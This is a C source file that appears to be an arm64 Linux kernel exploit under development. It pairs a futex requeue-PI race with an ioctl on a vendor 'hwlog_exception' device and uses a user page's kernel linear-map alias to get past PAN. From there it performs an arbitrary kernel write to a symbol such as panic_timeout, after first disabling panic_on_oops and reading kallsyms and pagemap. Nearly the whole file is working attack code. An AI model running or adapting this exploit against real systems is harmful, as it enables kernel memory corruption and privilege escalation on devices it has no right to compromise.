/* Can we reach our own mmap'd page through the kernel's linear map?
 *
 * This is the one idea that could break the "address known AND content
 * controlled" deadlock:
 *
 *   - an anonymous page we mmap is fully under our control (content)
 *   - /proc/self/pagemap exposes its PFN to root (measured: pfn=0x4203b)
 *   - the kernel linear-maps all RAM at linear_base, so the same physical page
 *     also lives at   linear_base + (pfn << 12)   (address, and it is a KERNEL
 *     address, so PAN -- which only forbids EL1 access to EL0 pages -- does not
 *     apply to it)
 *
 * If that alias is real, we get both properties on one object for the first time.
 *
 * The test: mmap a page, write a magic value into it, compute the alias, and have
 * the kernel dereference the alias (via the proven waiter->lock path).  If the
 * kernel reads our magic instead of faulting, the alias works.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380
#define PAGE             4096ul

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_did_ioctl;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));
static uint64_t g_lock_val;

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);

    while (!g_go) __asm__ __volatile__("yield" ::: "memory");
    ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    g_did_ioctl = 1;
    for (;;) __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}


/* Resolve a symbol via /proc/kallsyms (kptr_restrict=0 gives real addresses). */
static unsigned long long ksym(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return 0;
    /* kallsyms is large; a 512-byte buffer is enough for its lines but the scan
     * must not stop early.  Count lines so a truncated read is visible. */
    char line[1024], type, sym[512];
    unsigned long long addr, found = 0;
    long n = 0;
    while (fgets(line, sizeof line, f)) {
        n++;
        if (sscanf(line, "%llx %c %511s", &addr, &type, sym) != 3) continue;
        if (!strcmp(sym, name)) { found = addr; break; }
    }
    fclose(f);
    printf("[al] ksym(%-16s) -> %#llx after %ld lines\n", name, found, n);
    return found;
}

/* Read the linear-map base from the kernel's own boot banner. */
static uint64_t linear_base(void)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[4096];
    uint64_t base = 0;
    static const char tag[] = "memory  : 0x";
    int eagain = 0;
    for (int i = 0; i < 400000 && eagain < 4000; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { eagain++; usleep(200); continue; } break; }
        eagain = 0;
        b[n] = 0;
        char *p = strstr(b, tag);
        if (p) { base = strtoull(p + sizeof(tag) - 1, NULL, 16); break; }
    }
    close(fd);
    return base;
}

/* PFN of a user page, via /proc/self/pagemap (root sees the real value). */
static uint64_t pfn_of(void *p)
{
    int fd = open("/proc/self/pagemap", O_RDONLY);
    if (fd < 0) return 0;
    uint64_t e = 0;
    off_t off = ((uintptr_t)p / PAGE) * sizeof(e);
    if (pread(fd, &e, sizeof e, off) != (ssize_t)sizeof e) { close(fd); return 0; }
    close(fd);
    if (!(e >> 63)) return 0;
    return e & ((1ull << 55) - 1);
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);

    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }

    uint64_t lb = linear_base();
    printf("[al] linear_base=%#llx\n", (unsigned long long)lb);
    if (!lb) { printf("[al] cannot read linear base\n"); return 1; }

    /* A page we fully control. */
    unsigned char *u = mmap(NULL, PAGE, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (u == MAP_FAILED) { perror("mmap"); return 1; }
    memset(u, 0, PAGE);

    /* Fault the page in for real, then read the PFN twice to make sure it is
     * stable.  A PFN taken before the page is populated would be ~0 and the
     * alias would point at unrelated memory. */
    for (size_t i = 0; i < PAGE; i += 64)
        u[i] = (unsigned char)(i & 0xff);
    uint64_t pfn = pfn_of(u);
    uint64_t pfn2 = pfn_of(u);
    printf("[al] user page %p pfn=%#llx (recheck %#llx, stable=%d)\n", u,
           (unsigned long long)pfn, (unsigned long long)pfn2, pfn == pfn2);
    if (!pfn) { printf("[al] pagemap gave no PFN\n"); return 1; }

    /* arm64 maps   virt = (phys - PHYS_OFFSET) | PAGE_OFFSET, so the linear
     * alias of a PFN is  lb + (phys - PHYS_OFFSET), not lb + phys.  PHYS_OFFSET
     * is read from the kernel (phystart_addr); earlier measurements gave
     * 0x40000000, which is also what QEMU's virt machine leaves below RAM. */
    uint64_t phys = pfn << 12;
    unsigned long long phystart = ksym("phystart_addr");
    uint64_t phys_off = 0;
    if (phystart) {
        int fdm = open("/dev/mem", O_RDONLY);   /* not available; fall back */
        if (fdm >= 0) close(fdm);
    }
    /* phystart_addr is a variable, not its value; use the measured constant. */
    phys_off = 0x40000000ull;
    uint64_t alias_raw = lb + phys;
    uint64_t alias = (phys >= phys_off) ? lb + (phys - phys_off) : lb + phys;
    printf("[al] phys=%#llx phys_off=%#llx alias(raw)=%#llx alias(corrected)=%#llx\n",
           (unsigned long long)phys, (unsigned long long)phys_off,
           (unsigned long long)alias_raw, (unsigned long long)alias);
    printf("[al] linear alias = %#llx  (kernel address of our own page)\n",
           (unsigned long long)alias);

    /* Build a self-consistent chain entirely inside this page, addressed through
     * the linear alias (a KERNEL address, so PAN does not apply):
     *     A        = alias
     *     *(A+0x10)= T2            (also inside the page)
     *     *(T2+0x38)= A            -> satisfies the brk assertion
     *     *(A+0x18)= a real task_struct  (the walk dereferences task+0x998)
     */

    /* If argv[1] gives a write target, aim the store at it:
     *   x27 = *(A+0x10)  =>  str x24,[x27,#24] writes to x27+0x18
     * so set *(A+0x10) = target - 0x18.
     * Otherwise keep the self-referential T2 so the walk is clean. */
    /* The glargs parser hands us the raw cmdline field, which can carry a
     * trailing newline or other kernel-parameter residue.  Trim it before any
     * string comparison. */
    if (argc > 1) {
        char *a = argv[1];
        size_t L = strlen(a);
        while (L && (a[L-1] == '\n' || a[L-1] == ' ' || a[L-1] == '\t' ||
                     a[L-1] == '\r' || a[L-1] == '='))
            a[--L] = 0;
        printf("[al] argc=%d argv[1]=[%s] (len %zu)\n", argc, a, L);
    } else {
        printf("[al] argc=%d (no args)\n", argc);
    }
    fflush(stdout);
    unsigned long long task = ksym("init_task");
    printf("[al] task_struct (init_task) = %#llx\n", task);
    unsigned long long wtarget = 0;
    if (argc > 1) {
        /* Accept a symbol name (resolved via kallsyms, so it survives KASLR) or
         * a literal address. */
        if ((argv[1][0] >= 'a' && argv[1][0] <= 'z') ||
            (argv[1][0] >= 'A' && argv[1][0] <= 'Z'))
            wtarget = ksym(argv[1]);
        else
            wtarget = strtoull(argv[1], NULL, 0);
        printf("[al] write target symbol=%s -> %#llx\n", argv[1], wtarget);
        /* Fallback: derive fixed-offset symbols from init_task, which kallsyms
         * resolves reliably.  panic_timeout is init_task + 0x80e4 in this build. */
        if (!wtarget && !strcmp(argv[1], "panic_timeout") && task)
            wtarget = task + 0x80e4;
        printf("[al] resolved target = %#llx\n", wtarget);
    }
    if (wtarget) {
        *(uint64_t *)(u + 0x10) = wtarget - 0x18;
        printf("[al] WRITE MODE: *(A+0x10)=%#llx -> store lands at %#llx\n",
               (unsigned long long)(wtarget - 0x18), wtarget);
    } else {
        *(uint64_t *)(u + 0x10) = alias + 0x100;   /* T2 */
    }
    printf("[al] verify user-side *(u+0x10)=%#llx\n", *(uint64_t *)(u + 0x10));
    *(uint64_t *)(u + 0x18) = task;            /* real task_struct */
    *(uint64_t *)(u + 0x100 + 0x38) = alias;   /* *(T2+0x38) = A -> assertion holds */
    printf("[al] laid out: *(A+0x10)=%#llx *(A+0x18)=%#llx *(T2+0x38)=%#llx\n",
           (unsigned long long)(alias + 0x100), task, (unsigned long long)alias);

    /* Ask the kernel to dereference the alias through the proven path.
     * If the alias is real, the kernel will read our marker from it; if not, we
     * get a fault at the alias address. */
    g_lock_val = alias;

    void *pg = mmap(NULL, PAGE, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) { printf("[al] no hwlog_exception\n"); return 1; }
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    printf("[al] fd=%d minor=%d\n", g_fd, minor);

    memset(g_buf, 0, sizeof g_buf);
    uint64_t *w = (uint64_t *)(g_buf + WAITER_OFF);
    w[0x38/8] = g_lock_val;
    *(uint32_t *)((char *)w + 0x40) = 139;

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);
    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[al] requeue=%ld errno=%d\n", r, errno);

    /* Snapshot panic_timeout so a successful write is observable afterwards.
     * /proc/sys/kernel/panic is the sysctl view of the same variable. */
    if (wtarget) {
        char b[64] = {0};
        int pf = open("/proc/sys/kernel/panic", O_RDONLY);
        if (pf >= 0) { read(pf, b, sizeof b - 1); close(pf); }
        printf("[al] panic(before) = %s", b[0] ? b : "(unreadable)\n");
        fflush(stdout);
    }

    g_go = 1;
    for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[al] RETURNED (no fault)\n");

    if (wtarget) {
        char b[64] = {0};
        int pf = open("/proc/sys/kernel/panic", O_RDONLY);
        if (pf >= 0) { read(pf, b, sizeof b - 1); close(pf); }
        printf("[al] panic(after) = %s", b[0] ? b : "(unreadable)\n");
        printf("[al] alias low32 = %#x\n", (unsigned)(alias & 0xffffffffu));
    }
    fflush(stdout);
    for (;;) pause();
    return 0;
}
